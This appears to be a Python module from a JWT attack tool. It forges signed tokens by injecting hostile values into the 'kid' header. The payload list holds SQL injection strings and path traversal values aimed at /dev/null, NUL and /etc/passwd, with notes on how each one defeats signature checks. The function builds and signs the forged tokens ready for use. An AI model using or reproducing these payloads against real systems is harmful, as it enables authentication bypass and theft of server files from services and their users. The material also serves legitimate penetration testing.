import hashlib
import hmac
import json
from typing import Any

from .utils import decode_token, b64url_encode

# Each entry: kid value to inject, signing secret (None = cannot auto-sign), notes.
_PAYLOADS: list[dict[str, Any]] = [
    {
        "name": "sql_union",
        "description": "SQL UNION - server query returns attacker-controlled key",
        "kid": "' UNION SELECT 'pwned_secret'-- -",
        "secret": "pwned_secret",
        "notes": (
            "Works when server runs: SELECT key FROM keys WHERE kid='<kid>'\n"
            "The UNION injects 'pwned_secret' as the returned key row.\n"
            "Sign this token with secret='pwned_secret'."
        ),
    },
    {
        "name": "sql_true",
        "description": "SQL tautology - may cause server to use first key in table",
        "kid": "x' OR '1'='1",
        "secret": "",
        "notes": (
            "Returns all rows from the keys table; server likely uses the first.\n"
            "Try signing with empty string or common default secrets."
        ),
    },
    {
        "name": "path_dev_null",
        "description": "Path traversal -> /dev/null (Linux) - empty-string HMAC key",
        "kid": "../../../../dev/null",
        "secret": "",
        "notes": (
            "Server reads kid as a filesystem path and loads it as the HMAC key.\n"
            "/dev/null contains 0 bytes, so the effective secret is an empty string.\n"
            "Linux/macOS targets only."
        ),
    },
    {
        "name": "path_win_nul",
        "description": "Path traversal -> NUL device (Windows) - empty-string HMAC key",
        "kid": "..\\..\\..\\..\\NUL",
        "secret": "",
        "notes": (
            "Windows equivalent of /dev/null. Sign with empty string.\n"
            "Windows targets only."
        ),
    },
    {
        "name": "path_passwd",
        "description": "Path traversal -> /etc/passwd (speculative)",
        "kid": "../../../../etc/passwd",
        "secret": None,
        "notes": (
            "Speculative: requires the server to read file contents as the HMAC key\n"
            "AND for /etc/passwd to be readable. If it works, exfiltrate the file\n"
            "content first, then use it as the signing secret."
        ),
    },
]


def generate_kid_payloads(token: str) -> list[dict[str, Any]]:
    """
    Return kid injection token variants, each pre-signed where the secret is known.
    Variants where the secret cannot be predetermined include token=None.
    """
    header, _, _ = decode_token(token)
    payload_b64 = token.strip().split('.')[1]

    results = []
    for p in _PAYLOADS:
        new_header = dict(header)
        new_header['kid'] = p['kid']
        new_header['alg'] = 'HS256'
        header_b64 = b64url_encode(json.dumps(new_header, separators=(',', ':')).encode())
        signing_input = f"{header_b64}.{payload_b64}"

        crafted_token = None
        if p['secret'] is not None:
            sig = hmac.new(p['secret'].encode(), signing_input.encode(), hashlib.sha256).digest()
            crafted_token = f"{signing_input}.{b64url_encode(sig)}"

        results.append({
            "name": p['name'],
            "description": p['description'],
            "kid": p['kid'],
            "secret": p['secret'],
            "token": crafted_token,
            "notes": p['notes'],
        })

    return results
